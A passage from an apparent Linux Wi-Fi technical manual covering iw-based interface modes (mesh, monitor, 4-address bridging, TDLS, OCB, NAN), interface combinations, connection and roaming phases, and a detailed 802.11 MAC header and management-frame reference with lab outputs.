Discovery is real: each radio finds the other's **P2P device address**
(`42:…`, distinct from the `02:…` wlan MAC), and the `P2P-device` entity shows
in `iw dev` as an unnamed non-netdev interface. **GO negotiation did not
complete on `mac80211_hwsim`** (the `p2p_connect` returns `FAIL` and no
`p2p-wlan0-N` group vif forms), so that step is shown but labelled
not-reproducible here — it needs real peers (or a more elaborate two-stack
WPS exchange) to finish.

**Ecosystem notes.** Android exposes P2P as "Wi-Fi Direct" and uses it heavily
for Miracast display and Nearby Share. On the Linux desktop, **NetworkManager**
has P2P support (`nmcli dev wifi p2p` / the `wifi-p2p` connection type) layered
on wpa_supplicant. **iwd historically did not implement Wi-Fi Direct**; check
your iwd version before relying on it (the lab's iwd 3.8 is a station/AP daemon,
not a P2P one). Monitor the actual group interface with `iw dev` — a formed
group shows a `p2p-wlan0-N` vif of type `P2P-GO` or `P2P-client`.

## 6.5 Mesh (802.11s)

**802.11s** is standardised Wi-Fi mesh: mesh points (`NL80211_IFTYPE_MESH_POINT`)
discover and **peer** with neighbours that share a **mesh ID**, and the kernel's
**HWMP** (Hybrid Wireless Mesh Protocol) selects multi-hop paths automatically.
The network is self-forming and self-healing — lose a node and HWMP reroutes.
A node that also bridges to a wired LAN is a **mesh gate** (proxy), tracked in
the mesh proxy path table. Unlike the many *proprietary* mesh systems (Google
Wifi, eero, and vendor "whole-home mesh" kits, which use private protocols and
often a dedicated backhaul radio), 802.11s is an open, interoperable layer-2
mesh that any mac80211 driver advertising `mesh point` can join.

Stand up a two-node mesh with `iw`:

```sh
ip link set wlan0 down
iw dev wlan0 set type mp
ip link set wlan0 up
iw dev wlan0 mesh join lab-mesh freq 2412 HT20
# same mesh ID / freq on the other node; peering is automatic
```

```
$ iw dev wlan0 set type mp
$ iw dev wlan0 mesh join lab-mesh freq 2412 HT20
$ iw dev wlan0 info
Interface wlan0
	type mesh point
	channel 1 (2412 MHz), width: 20 MHz
$ iw dev wlan0 station dump                 # the peered mesh point
Station 02:00:00:00:01:00 (on wlan0)
	mesh plink:	ESTAB                       # peer link established
	mesh airtime link metric: 4819
	mesh connected to gate:	no
	authorized:	yes
$ iw dev wlan0 mpath dump                    # HWMP forwarding table
DEST ADDR  NEXT HOP  IFACE  SN  METRIC  QLEN  EXPTIME  ...
$ iw dev wlan0 mpp dump                       # proxy (gate) table
DEST ADDR  PROXY NODE  IFACE
```

The two mesh points peer automatically: `mesh plink: ESTAB` confirms the secured
peer link, and the HWMP **airtime link metric** is populated. The `mpath`/`mpp`
tables are empty here because with two directly-reachable nodes there are no
multi-hop paths or proxied external stations yet; add a third node (or a gate
bridging to Ethernet) and rows appear. After peering, `station dump` lists mesh
peers; `mpath dump` is the HWMP
forwarding table (destination → next hop) and `mpp dump` is the proxy table
(external MACs reachable through a gate). For an **encrypted** mesh, wpa_supplicant
authenticates peers with **SAE**: run it with a network block using `mode=5`
(mesh) and `key_mgmt=SAE` instead of `iw mesh join` (the older `authsae` daemon
did the same before this was in wpa_supplicant). `batman-adv` is a popular
layer-2 routing layer often run *over* 802.11s or over ad-hoc links for larger
community meshes. Leave with `iw dev wlan0 mesh leave`.

## 6.6 Monitor

**Monitor mode** (`NL80211_IFTYPE_MONITOR`) is a passive receiver: the vif is
not associated to anything and hands every frame the radio hears on its channel
— with a **radiotap** header prepended — up to user space. It is the basis of
all sniffing and, with injection, of frame-crafting. This chapter covers only
*entering* the mode and its flags; actually **capturing, decoding and injecting
is Chapter 17** (radiotap layout, `tcpdump`/`tshark`/Wireshark, `aireplay`,
Scapy) — cross-reference it, this is not repeated here.

Two ways in — a dedicated monitor vif beside the managed one, or converting the
interface in place:

```sh
# (a) add a dedicated monitor vif (keep wlan0 managed/connected if combos allow)
iw phy phy0 interface add mon0 type monitor
ip link set mon0 up

# (b) convert the existing interface
ip link set wlan0 down
iw dev wlan0 set type monitor
ip link set wlan0 up
```

Monitor **flags** tune what the vif delivers and are set at creation:

| Flag | Delivers |
|---|---|
| `fcsfail` | frames that failed the FCS (CRC) check |
| `control` | control frames (ACK, RTS/CTS, Block-Ack) |
| `otherbss` | frames from BSSes other than the one you are on |
| `cook` | cooked (mac80211-processed) frames rather than raw |
| `active` | an "active monitor" that ACKs frames addressed to its MAC |

```sh
iw phy phy0 interface add mon0 type monitor flags control otherbss
iw dev mon0 set channel 6            # or: iw dev mon0 set freq 2412 HT20
```

```
$ iw phy phy0 interface add mon0 type monitor
$ ip link set mon0 up
$ iw dev mon0 info
Interface mon0
	type monitor
$ iw dev                                 # monitor vif beside the managed one
phy#0
	Interface mon0
		type monitor
	Interface wlan0
		type managed
$ iw dev mon0 del

$ iw dev wlan0 set type monitor          # (b) convert in place
$ iw dev wlan0 info
Interface wlan0
	type monitor
	channel 1 (2412 MHz), width: 20 MHz (no HT)
```

FullMAC devices often cannot do monitor mode or injection at all (Section 10.2);
SoftMAC cards (ath9k, iwlwifi, mt76) are the reliable choice. Set the channel
after entering the mode, since a monitor vif has no association to pin it.

## 6.7 WDS / 4-address / repeater and bridging

A normal infrastructure data frame carries **three** MAC addresses, which is
enough for STA↔AP but loses the original source/destination when you try to
bridge a whole Ethernet segment through a station. **4-address mode** adds the
fourth address so the link is a transparent layer-2 pipe — the basis of
**wireless bridges and repeaters**. (The old `NL80211_IFTYPE_WDS` type did this
with static peer links; it is deprecated. Modern setups use `4addr` on ordinary
`AP`/`STA` vifs.)

Why you need it: put a plain managed STA in a Linux bridge and it does **not**
transparently bridge — the AP sees the STA's MAC as the source of everything,
so other hosts behind the STA are invisible. 4-address mode fixes this by
preserving the real src/dst in the extra address fields.

**A bridging repeater (STA side + AP side):**

```sh
# Uplink STA in 4-address mode (the AP must permit WDS for this client):
iw dev wlan1 set 4addr on
wpa_supplicant -B -i wlan1 -c /etc/wpa_supplicant/uplink.conf
ip link set wlan1 master br0            # now it bridges transparently

# Upstream AP (hostapd) must offer per-STA WDS:
#   wds_sta=1
#   wds_bridge=br0        # auto-bridge each 4addr client's wds iface
```

```
$ iw dev wlan1 set 4addr on            # STA side: enable 4-address mode
$ iw dev wlan1 info
Interface wlan1
	type managed
	4addr: on
$ iw dev wlan1 link
Connected to 02:00:00:00:00:00 (on wlan1)
	SSID: lab-wds
$ iw dev                               # AP side: a per-client wds vif appears
phy#0
	Interface wlan0.sta1
		type AP/VLAN                   # the 4addr client's data path
		addr 02:00:00:00:00:00
		4addr: on
	Interface wlan0
		ssid lab-wds
		type AP
```

On the AP, each 4addr client appears as its own dynamically-created `wds`
interface (an `AP_VLAN`-type vif, Section 6.2.3) that hostapd can auto-add to
`wds_bridge`. For a **two-radio repeater** (one radio as STA to the upstream,
one as AP to downstream clients) you run hostapd on one phy and wpa_supplicant
on the other and bridge them; with a single radio you use one phy in an AP+STA
combination (Section 6.11). Where true L2 bridging is not required, lighter
alternatives exist: OpenWrt's **relayd** (a layer-3 "pseudo-bridge" that proxies
ARP) for a repeater without 4addr, or **batman-adv** for routed meshing
(Section 6.5).

## 6.8 TDLS

**Tunneled Direct Link Setup** lets two stations *already associated to the same
AP* set up a **direct** link to each other, bypassing the AP for their mutual
traffic while staying in the infrastructure BSS. It is **not** a separate
iftype — both vifs stay `NL80211_IFTYPE_STATION`; TDLS is a signalling exchange
(TDLS Setup frames, tunnelled through the AP to discover the peer, then direct).
Use case: two devices near each other on a congested AP — say a laptop streaming
to a TV on the same network — get a fast direct path and **offload the AP**.

```sh
# from one associated station, to the peer's MAC:
iw dev wlan0 tdls discover   <peer-mac>
iw dev wlan0 tdls setup      <peer-mac>
iw dev wlan0 tdls teardown   <peer-mac>
# wpa_supplicant equivalents: wpa_cli tdls_discover / tdls_setup / tdls_teardown
```

```
# two stations (wlan1, wlan2) are both associated to the same AP (wlan0)
$ wpa_cli -i wlan1 tdls_discover 02:00:00:00:02:00
OK
$ wpa_cli -i wlan1 tdls_setup 02:00:00:00:02:00
OK
$ iw dev wlan1 station get 02:00:00:00:02:00
Station 02:00:00:00:02:00 (on wlan1)
	TDLS peer:	yes                  # a TDLS peer entry was created
	authorized:	no                   # ... but the direct link is not up
	authenticated:	no
	associated:	no
```

The AP must allow TDLS (most do; it is transparent to it). TDLS underlies
features like **802.11z** direct links and is a building block for some Miracast
paths. On `mac80211_hwsim` the signalling can be issued but a direct link does
not reliably come up over the shared virtual medium, so the demo above issues
the commands and labels the link state honestly.

## 6.9 OCB (802.11p / V2X)

**OCB — "Outside the Context of a BSS"** (`NL80211_IFTYPE_OCB`) is the mode for
**802.11p / ITS-G5 / V2X**: vehicles and roadside units exchange safety messages
with **no association, no authentication and no scanning** — there is no time to
join a BSS when cars pass at closing speed. Nodes just transmit and receive on a
fixed ITS channel in the 5.9 GHz band, typically in **10 MHz** channels. It
corresponds to the MIB variable `dot11OCBActivated=true`.

```sh
ip link set wlan0 down
iw dev wlan0 set type ocb
ip link set wlan0 up
iw dev wlan0 ocb join 5900 10MHz     # ITS frequency (MHz) and channel width
```

```
$ iw dev wlan0 set type ocb
$ iw dev wlan0 info
Interface wlan0
	type outside context of a BSS            # OCB iftype entered
$ iw dev wlan0 ocb join 5900 10MHz
kernel reports: invalid channel definition
command failed: Invalid argument (-22)       # 5.9 GHz not allowed here
```

Entering the OCB iftype works, but **the join was rejected**: the lab runs in
the world regulatory domain (`country 00`), which does not permit the 5.9 GHz
ITS band, so the kernel refuses the channel (`-EINVAL`). On real hardware you
need a regulatory domain that allows the 802.11p band (and firmware that
supports OCB) for `ocb join` to succeed — a good illustration that
BSS-starting modes must pick a *regulatory-legal* channel (Section 6.11).
Above the MAC, real deployments run the ETSI ITS-G5 or IEEE WAVE/1609 stack and
exchange CAM/DENM (or BSM) messages. OCB is a niche mode — it needs 5.9 GHz
regulatory permission that most domains restrict, and driver/firmware support is
limited to a few chipsets. Leave with `iw dev wlan0 ocb leave`.

## 6.10 NAN / Wi-Fi Aware

**Wi-Fi Aware** (the Wi-Fi Alliance name for **NAN — Neighbour Awareness
Networking**) is continuous, infrastructure-less **service discovery**: devices
form a synchronised cluster and publish/subscribe to services ("who nearby
offers printing / this game / this app?") at very low power, then optionally set
up a NAN **data path** for the actual traffic. Two iftypes model it:
`NL80211_IFTYPE_NAN` (a non-netdev control entity, started with
`NL80211_CMD_START_NAN`) and `NL80211_IFTYPE_NAN_DATA` (a netdev for the data
path, which can only come up once NAN is running).

**Linux support is limited.** cfg80211 has the NAN commands
(`NL80211_CMD_START_NAN`, `_ADD_NAN_FUNCTION`, …) and `nl80211.h` defines the
iftypes, but there is **no first-class `iw`/daemon workflow** the way there is
for station/AP/mesh, and few drivers implement it (`mac80211_hwsim` carries only
a NAN stub, per the drivers chapter, Chapter 11). On real hardware NAN is mostly
an Android feature today. So NAN is **described here, not demonstrated** — it is
not reproducible on hwsim beyond confirming the iftype exists in the supported
list (Section 6.1). Treat Linux desktop NAN as experimental.

## 6.11 Multiple VIFs and interface combinations

![Figure 6.2: one phy hosts several vifs, each in its own iftype, within the driver's valid combinations](diagrams/ch06-vifs.svg)

A single phy can run several vifs at once — the whole point of "AP+STA on one
card", "monitor while connected", "STA + P2P", or "AP + mesh". What is legal is
**not** your choice but the driver's, advertised in `iw phy phy0 info` under
**"valid interface combinations"**. A combination line reads like:

```
valid interface combinations:
  * #{ managed } <= 2, #{ AP, P2P-GO } <= 1, #{ P2P-client } <= 1,
    total <= 3, #channels <= 1
```

which means "up to two managed vifs, at most one AP/GO, one P2P client, three
vifs total, all **on one channel**". That last constraint is the common catch:
most cards are **single-channel** across all their vifs, so an AP and a STA on
the same card must share a channel — a repeater's uplink and downlink end up on
the same channel, halving throughput. Some radios advertise `#channels <= 2`
(multi-channel concurrency) to escape that.

Create a second vif rather than retyping the first:

```sh
iw phy phy0 interface add ap0  type __ap        # add an AP vif beside wlan0
iw phy phy0 interface add mon0 type monitor     # monitor-while-connected
iw dev ap0 del                                  # remove a vif
```

The live combinations block for the lab radio is in Section 6.1's output.

**MLO (802.11be Multi-Link Operation).** Wi-Fi 7 lets one logical station use
**several links (bands/channels) at once** under a single MAC — a different axis
of "multiple" from multiple vifs. In cfg80211 this is modelled with per-link
state on one interface (link IDs), not as extra iftypes; it is a capability of
the radio and driver. It is introduced with the standards in Chapter 2 and the
stack handling is Section 10.4 / Chapter 9 (security binds across links); here
it is enough to know MLO is *one* station spanning links, distinct from running
several vifs.

**DFS and channel width.** On 5 GHz DFS channels an `AP`/mesh/IBSS starter must
perform a **Channel Availability Check** and may be bumped off by radar (a
**CSA** — channel switch announcement), which interacts with the widths above
(an 80/160 MHz AP occupies several sub-channels, any of which being radar-hit
forces a move). Bands, DFS and width are Chapter 3; the point for *modes* is
that only BSS-starting modes (AP, IBSS, mesh, OCB) pick and must defend a
channel, whereas a station or monitor just follows one.

## 6.12 Choosing a mode: a decision guide

| I want to … | Use | Mode / iftype | Section |
|---|---|---|---|
| Connect my machine to a Wi-Fi network | station | `STATION` | 6.2.1 |
| Run a Wi-Fi network / share my internet | AP / SoftAP hotspot | `AP` | 6.2.2–6.2.4 |
| Separate clients onto VLANs on one SSID | AP + dynamic VLAN | `AP_VLAN` | 6.2.3 |
| Connect two laptops with no AP (quick, legacy) | ad-hoc | `ADHOC` | 6.3 |
| Connect to a phone/TV/printer directly | Wi-Fi Direct | `P2P_GO`/`P2P_CLIENT` | 6.4 |
| Build a self-healing multi-hop network | 802.11s mesh | `MESH_POINT` | 6.5 |
| Sniff / inject frames on a channel | monitor | `MONITOR` | 6.6 (capture Ch.17) |
| Bridge a whole LAN over Wi-Fi / repeater | 4-address WDS | 4addr on `AP`/`STA` | 6.7 |
| Offload AP for two nearby associated STAs | TDLS | (stays `STATION`) | 6.8 |
| Do vehicular / V2X safety messaging | OCB | `OCB` | 6.9 |
| Discover nearby services at low power | NAN / Wi-Fi Aware | `NAN` | 6.10 |

Cross-references: the scan/auth/assoc sequence and roaming are **Chapter 7**;
security per mode (WPA2/WPA3/SAE/OWE, PMF, enterprise VLANs) is **Chapter 9**;
daemon configuration in depth (wpa_supplicant, hostapd, iwd, NetworkManager) is
**Chapter 13**; the cfg80211/mac80211 internals of iftypes and vif handling are
**Section 10.4**; monitor-mode capture, radiotap and injection are **Chapter
17**.

# 7. Connecting: Scanning, Authentication, Association

![Figure 7.1: scan, authenticate, associate and the 4-way handshake](diagrams/seq-connect.svg)

A station joins an infrastructure network in four phases:

1. **Scan.** *Passive* — listen for **Beacons** (sent ~10×/s) on each channel; or
   *active* — send a **Probe Request** (optionally for a specific SSID) and
   collect **Probe Responses**. `iw dev wlan0 scan` triggers this.
2. **Authenticate (802.11).** The legacy link-layer step: *Open System* (a
   formality, the real security is later) or, for WPA3, **SAE** commit/confirm
   here. (The obsolete *Shared Key* WEP authentication is a security negative.)
3. **Associate.** The station sends an **Association Request** listing its rates
   and capabilities (HT/VHT/HE/EHT, RSN/security); the AP replies with an
   **Association Response** and an association ID (AID).
4. **Key exchange.** On a protected network the **4-way handshake** (§9.5)
   derives the session keys; only then does data flow.

## 7.1 Roaming (802.11k/v/r)

In an ESS a moving station switches APs:

- **802.11k** — the AP gives a **neighbor report** so the station knows where to
  look instead of scanning blindly.
- **802.11v** — **BSS transition management**: the AP can *suggest* (or steer) a
  station to a better AP.
- **802.11r** — **fast BSS transition**: pre-authenticate so the handshake does
  not repeat at each roam, keeping voice calls alive. On Linux, `wpa_supplicant`
  and `iwd` implement all three.


# 8. 802.11 Frame Formats and Information Elements

Everything a Wi-Fi network does — advertising itself, admitting a station,
carrying a packet, acknowledging it, tearing the link down — is a frame on the
air with a precise byte layout. This chapter is the frame-format reference: the
general MAC header, every management/control/data subtype, the information
elements they carry, the EAPOL-Key frames of the 4-way handshake, and the
**radiotap** pseudo-header a monitor interface prepends at capture time. For
each structure there is a field table or bit diagram, field sizes and meanings,
an example in hex, and a one-line "how it shows in Wireshark".

The *mechanics* of capturing (monitor mode, `tcpdump`/`tshark`/Wireshark,
radiotap on the wire, injection) live in **Chapter 17**; this chapter maps each
**frame** to what a sniffer displays and cross-references Chapter 17 for the
tooling rather than re-teaching it. The cryptography behind the keys named here
(PMK/PTK/GTK, CCMP/GCMP, BIP) is in **Chapter 9**; the attack and detection use
of these frames is in **Chapter 18**. Annex C lists the type/subtype values.

Field values in this chapter are taken from IEEE 802.11-2020 and the
802.11ax/802.11be amendments, cross-checked against the Linux
`include/linux/ieee80211.h` definitions and the Wireshark `wlan` dissector;
where a field only exists on a true PHY and cannot appear in the mac80211_hwsim
lab (§8.9), it is labelled **spec-only**.

A note on **endianness and bit order.** All multi-octet 802.11 header fields are
**little-endian** on the air (so is radiotap); the EAPOL-Key descriptor inside a
data frame is **big-endian** (it is an IEEE 802.1X structure). Bit diagrams in
this chapter are drawn **LSB-first** (bit 0 on the left), the order the fields
are transmitted and the order `ieee80211.h` masks them.

## 8.1 The general MAC frame

![Figure 8.1: the general 802.11 MAC header, variable in length by frame type](diagrams/ch05-mac-frame.svg)

Every frame begins with a **MAC header** and ends with a 4-octet **FCS**. The
header is variable length: the two-octet Frame Control and Duration/ID and the
first address are always present; the second and third addresses, Sequence
Control, a fourth address, QoS Control and HT Control appear only for the frame
types that use them. The longest header (data frame, four addresses, QoS + HT
Control) is 36 octets; a bare ACK is just 10.

```text
 octets: 2        2       6     6     6     2      6     2       4     0..n   4
        +--------+--------+-----+-----+-----+------+-----+-------+-----+------+----+
        | Frame  |Duration|Addr |Addr |Addr | Seq  |Addr | QoS   | HT  |Frame |FCS |
        | Control| / ID   |  1  |  2  |  3  | Ctl  |  4  | Ctl   | Ctl | Body |    |
        +--------+--------+-----+-----+-----+------+-----+-------+-----+------+----+
         always    always  always \--- present by type ---/  QoS   HTC   type  all
                                                             data   +Order data
```

| Field | Size | Present in |
|---|---|---|
| Frame Control | 2 | all frames |
| Duration/ID | 2 | all except some control (PS-Poll carries AID) |
| Address 1 | 6 | all frames (the receiver, RA) |
| Address 2 | 6 | all but ACK/CTS (the transmitter, TA) |
| Address 3 | 6 | management and data (BSSID/SA/DA) |
| Sequence Control | 2 | management and data (not control) |
| Address 4 | 6 | data only, and only when ToDS+FromDS (WDS/mesh) |
| QoS Control | 2 | QoS data/QoS Null subtypes only |
| HT Control | 4 | any frame with +HTC (Order bit) set |
| Frame Body | 0..n | management, data (control frames carry none) |
| FCS | 4 | all frames (CRC-32 over the whole MAC frame) |

### 8.1.1 Frame Control

![Figure 8.2: the Frame Control field, bit 0 first](diagrams/ch08-frame-control.svg)

```text
 bit:  0---1   2---3    4-------7    8    9    10    11   12    13     14      15
      +-------+-------+-----------+----+-----+----+-----+----+------+------+-------+
      |Proto  | Type  |  Subtype  |To  |From |More|Retry|Pwr |More  |Prot- |+HTC/  |
      |Ver(2) | (2)   |   (4)     |DS  |DS   |Frag|     |Mgmt|Data  |ected |Order  |
      +-------+-------+-----------+----+-----+----+-----+----+------+------+-------+
```

| Subfield | Bits | Meaning (`ieee80211.h` mask) |
|---|---|---|
| Protocol Version | 0–1 | always `00` for 802.11 (`FCTL_VERS 0x0003`) |
| Type | 2–3 | 00 mgmt, 01 control, 10 data, 11 extension (`FCTL_FTYPE 0x000c`) |
| Subtype | 4–7 | per type, Annex C (`FCTL_STYPE 0x00f0`) |
| To DS | 8 | frame is going to the distribution system (`FCTL_TODS 0x0100`) |
| From DS | 9 | frame is coming from the DS (`FCTL_FROMDS 0x0200`) |
| More Fragments | 10 | more fragments of this MSDU follow (`FCTL_MOREFRAGS 0x0400`) |
| Retry | 11 | a retransmission (duplicate-detection input) (`FCTL_RETRY 0x0800`) |
| Power Mgmt | 12 | sender will sleep after this frame (`FCTL_PM 0x1000`) |
| More Data | 13 | AP has buffered frames for a sleeping STA (`FCTL_MOREDATA 0x2000`) |
| Protected | 14 | body is encrypted (CCMP/GCMP/TKIP/WEP) (`FCTL_PROTECTED 0x4000`) |
| +HTC / Order | 15 | data: HT Control present; non-QoS data: strict order (`FCTL_ORDER 0x8000`) |

The combined Type+Subtype is what Wireshark calls `wlan.fc.type_subtype`. The
value is **not** the raw nibble: Wireshark packs type into bits 2–3 above
subtype, so Beacon (type 0, subtype 8) is `0x08`, Deauth (type 0, subtype 12) is
`0x0c`, QoS Data (type 2, subtype 8) is `0x28`. Annex C lists the common ones.

- **Example (hex).** `88 41` = Frame Control of a protected QoS Data frame from
  the AP: little-endian value `0x4188` → Protected=1 (bit14), ToDS=1 (bit8),
  type=10 (data), subtype=1000 (QoS Data). `80 00` = a Beacon (type 0, subtype
  8, no flags).
- **Wireshark / how it shows.** `wlan.fc.type`, `wlan.fc.subtype`,
  `wlan.fc.type_subtype`; individual flags `wlan.fc.tods`, `wlan.fc.frommds`,
  `wlan.fc.retry`, `wlan.fc.protected`, `wlan.fc.order`. The dissector shows
  Frame Control as an expandable tree with every flag decoded.

### 8.1.2 Duration/ID

Two octets, three interpretations selected by the top bits:

- **Duration (bit 15 = 0).** Microseconds to reserve the medium (the NAV, §5.3);
  the value covers the pending ACK/response. Overheard by every station to set
  its virtual carrier sense.
- **Association ID (PS-Poll, bits 15–14 = 11).** The low 14 bits are the AID of
  the station polling the AP for buffered traffic.
- **Fixed 0 / contention-free period** in a few legacy cases.

Wireshark: `wlan.duration`. A large duration on short frames is a classic NAV
(virtual jamming) signature (§18).

### 8.1.3 The four addresses and the DS bits

Each address is a 48-bit MAC. **Which role** each of the four fields plays is
decided by the To DS / From DS pair. The roles are RA (receiver), TA
(transmitter), DA (destination), SA (source) and BSSID:

| ToDS | FromDS | Addr 1 (RA) | Addr 2 (TA) | Addr 3 | Addr 4 | Case |
|---|---|---|---|---|---|---|
| 0 | 0 | DA | SA | BSSID | — | IBSS data; all management frames |
| 0 | 1 | DA | BSSID | SA | — | AP → station (infrastructure downlink) |
| 1 | 0 | BSSID | SA | DA | — | station → AP (infrastructure uplink) |
| 1 | 1 | RA | TA | DA | SA | WDS bridge / mesh (four-address, §8.1.7) |

Addr 1 (RA) is always present and is the only address in an ACK or CTS. For
management frames the three addresses are always DA, SA, BSSID — that is why a
sniffer reads `wlan.sa`/`wlan.da`/`wlan.bssid` directly off a beacon or probe.
`ieee80211_has_a4()` in the kernel is simply "ToDS and FromDS both set".

Wireshark: `wlan.ra`, `wlan.ta`, `wlan.da`, `wlan.sa`, `wlan.bssid` (the
dissector resolves the roles from the DS bits and also exposes the raw
`wlan.addr` for any of the four).

### 8.1.4 Sequence Control

Two octets: a 4-bit **Fragment Number** (0–15) and a 12-bit **Sequence Number**
(0–4095, wrapping). `ieee80211.h`: `SCTL_FRAG 0x000F`, `SCTL_SEQ 0xFFF0`, so the
sequence number is `(seq_ctrl & 0xFFF0) >> 4`.

```text
 bit:  0        3 4                     15
      +----------+------------------------+
      | Frag (4) |   Sequence number (12) |
      +----------+------------------------+
```

The sequence number is assigned per MSDU and repeated on retransmissions (which
set Retry), which is how a receiver drops duplicates — and how an IDS spots a
spoofed deauth whose sequence number does not fit the real station's run (§18).
Not present in control frames. Wireshark: `wlan.seq`, `wlan.frag`.

### 8.1.5 QoS Control

Present only in QoS data subtypes (QoS Data, QoS Null, …). Two octets whose
meaning differs slightly between frames sent by a station and by an AP:

| Bits | Field | Meaning (`ieee80211.h`) |
|---|---|---|
| 0–3 | TID | traffic identifier / user priority (`QOS_CTL_TID_MASK 0x000f`) |
| 4 | EOSP | end of service period (`QOS_CTL_EOSP 0x0010`) |
| 5–6 | Ack Policy | 00 normal, 01 no-ack, 10 no-explicit, 11 block-ack (`0x0060`) |
| 7 | A-MSDU present | body is an A-MSDU, not a single MSDU (`QOS_CTL_A_MSDU_PRESENT 0x0080`) |
| 8–15 | TXOP/queue size or Mesh Control present | AP: TXOP limit; STA: queue size; mesh bit `0x0100` |

The TID maps to the four EDCA access categories (voice/video/best-effort/
background, §5.3). The **A-MSDU present** bit is what tells a decoder the body is
an aggregate (§8.4.2). Wireshark: `wlan.qos.tid`, `wlan.qos.ack`,
`wlan.qos.amsdupresent`, `wlan.qos.eosp`.

- **Example (hex).** `06 00` = QoS Control with TID 6 (voice), normal ack, no
  A-MSDU.

### 8.1.6 HT Control (+HTC): HT, VHT and HE variants

When the **+HTC/Order** bit is set on a QoS data or management frame, a 4-octet
**HT Control** field follows Sequence Control (or QoS Control). It carries
link-adaptation and sounding feedback. The first one or two bits select the
variant:

| Variant | Selector | Carries |
|---|---|---|
| HT (802.11n) | bit 0 = 0 | Link Adaptation (MCS feedback, MFB/MRQ), CSI/steering, NDP announce |
| VHT (802.11ac) | bit 0 = 1, bit 1 = 0 | VHT MFB, GID-L/H, coding, FB Tx type |
| HE/EHT (802.11ax/be) | bits 0–1 = 11 | one or more **A-Control** subfields (OM, UPH, BSR, CAS, …) |

The HE/EHT variant replaces the fixed layout with a sequence of variable
**Aggregate Control (A-Control)** subfields (each a 4-bit Control ID + payload),
so a single HT Control field can carry Operating Mode, UL Power Headroom, Buffer
Status Report, etc. This field is **spec-only** in the lab: mac80211_hwsim rarely
emits +HTC, and the exact A-Control contents depend on a real rate-control loop.
Wireshark: `wlan.htc`, `wlan.htc.he`, `wlan.htc.he.a_control`.

### 8.1.7 The four-address case: WDS and mesh

With **ToDS = FromDS = 1** the header grows a fourth address and carries a frame
whose original source and final destination are both off the current link: a
**WDS** (Wireless Distribution System) bridge between APs, or an **802.11s mesh**
hop. Addr 1/2 are the radio-link RA/TA (this hop), Addr 3/4 are the end-to-end
DA/SA. Mesh frames additionally carry a **Mesh Control** subheader (mesh flags,
TTL, mesh sequence number) at the start of the body, signalled by the Mesh
Control bit in QoS Control.

```text
four-address data header (WDS/mesh), bytes:
 FC(2) Dur(2) Addr1/RA(6) Addr2/TA(6) Addr3/DA(6) SeqCtl(2) Addr4/SA(6)
   [QoSCtl(2)] [MeshCtl(6) if mesh] ... body ... FCS(4)
```

Wireshark shows all four under `wlan.addr` and decodes `wlan.mesh.*` when the
Mesh Control subheader is present.

## 8.2 Management frames (type 0)

Management frames build and maintain the link. They share a fixed three-address
header (DA, SA, BSSID) followed by **fixed fields** (type-specific, fixed size)
and then a list of **information elements** (§8.5). Until PMF (§8.6.5) protects
some of them, they travel in the clear on every network, which is why most of
the recon and attacks in Chapter 18 live here.

| Subtype | Value | Frame | Fixed fields (before IEs) |
|---|---|---|---|
| 0 | 0x00 | Association Request | Capability Info, Listen Interval |
| 1 | 0x01 | Association Response | Capability Info, Status Code, AID |
| 2 | 0x02 | Reassociation Request | Capability, Listen Interval, Current AP |
| 3 | 0x03 | Reassociation Response | Capability, Status Code, AID |
| 4 | 0x04 | Probe Request | (none; IEs only) |
| 5 | 0x05 | Probe Response | Timestamp, Beacon Interval, Capability |
| 6 | 0x06 | Timing Advertisement | Timestamp, Capability, (Time Adv IE) |
| 8 | 0x08 | Beacon | Timestamp, Beacon Interval, Capability |
| 9 | 0x09 | ATIM | (none) |
| 10 | 0x0a | Disassociation | Reason Code |
| 11 | 0x0b | Authentication | Auth Algorithm, Auth Seq, Status Code |
| 12 | 0x0c | Deauthentication | Reason Code |
| 13 | 0x0d | Action | Category, Action-specific |
| 14 | 0x0e | Action No Ack | Category, Action-specific (not acknowledged) |

(Subtype 7 is reserved; 15 reserved. Values match `IEEE80211_STYPE_*`.)

### 8.2.1 The common fixed fields

These appear across several management subtypes:

- **Capability Information (2 octets).** A bitmap advertised in Beacon, Probe
  Response and (Re)Association frames. Key bits (`WLAN_CAPABILITY_*`):

| Bit | Name | Meaning |
|---|---|---|
| 0 | ESS | infrastructure AP (1) vs IBSS |
| 1 | IBSS | ad-hoc |
| 4 | Privacy | encryption required (WEP/RSN present) |
| 5 | Short Preamble | legacy PHY option |
| 9 | QoS | 802.11e EDCA supported |
| 10 | Short Slot Time | 2.4 GHz slot timing |
| 12 | Radio Measurement | 802.11k |
| 14/15 | Delayed/Immediate Block Ack | block-ack support |

- **Listen Interval (2).** How many beacon intervals a station may sleep between
  wakeups (in (Re)Association Request).
- **Beacon Interval (2).** Time between beacons in TUs (1 TU = 1024 µs);
  typically 100 TU ≈ 102.4 ms (Beacon, Probe Response).
- **Timestamp (8).** The AP's TSF timer (µs), used to synchronise stations.
- **AID (2).** Association ID the AP assigns (Association Response).
- **Status Code (2), Reason Code (2), Auth Algorithm/Sequence (2 each).** Tables
  in §8.2.3–§8.2.5.

Wireshark: `wlan.fixed.capabilities`, `wlan.fixed.listen_ival`,
`wlan.fixed.beacon`, `wlan.fixed.timestamp`, `wlan.fixed.aid`.

### 8.2.2 Beacon, Probe Request and Probe Response

A **Beacon** (subtype 8) is the AP's periodic advertisement: 8-octet Timestamp,
2-octet Beacon Interval, 2-octet Capability, then the IE list (SSID, Supported
Rates, DS Parameter, TIM, Country, RSN, HT/VHT/HE/EHT, vendor…). A **Probe
Response** (subtype 5) has the identical fixed layout and nearly the same IEs,
sent as a unicast reply to a probe. A **Probe Request** (subtype 4) has *no*
fixed fields — just IEs (SSID the client is looking for, or wildcard; supported
rates; and increasingly HT/VHT/HE capabilities and an Extended Capabilities IE
that fingerprint the device).

- **Beacon body, bytes (fixed part + first IE).**

```text
 FC   Dur  DA(bcast)      SA/BSSID        BSSID           Seq
 80 00 00 00 ff ff ff ff ff ff aa bb cc dd ee ff aa bb cc dd ee ff 10 00
 | Timestamp (8)         | BI  | Cap | SSID IE: id len "LAB"      |
 01 02 03 04 05 06 07 08  64 00 11 04  00 03 4c 41 42  ...
```

Here `00 03 4c 41 42` is the SSID element: ID 0, length 3, "LAB". Beacon
Interval `64 00` = 100 TU; Capability `11 04` = ESS + Privacy + Short Slot Time.

- **Wireshark / how it shows.** `wlan.fc.type_subtype==0x08` (beacon),
  `==0x04`/`==0x05` (probe req/resp). The IE list is under `wlan.tag` /
  `wlan.ext_tag`; `wlan.ssid` reads the name directly. A beacon survey:
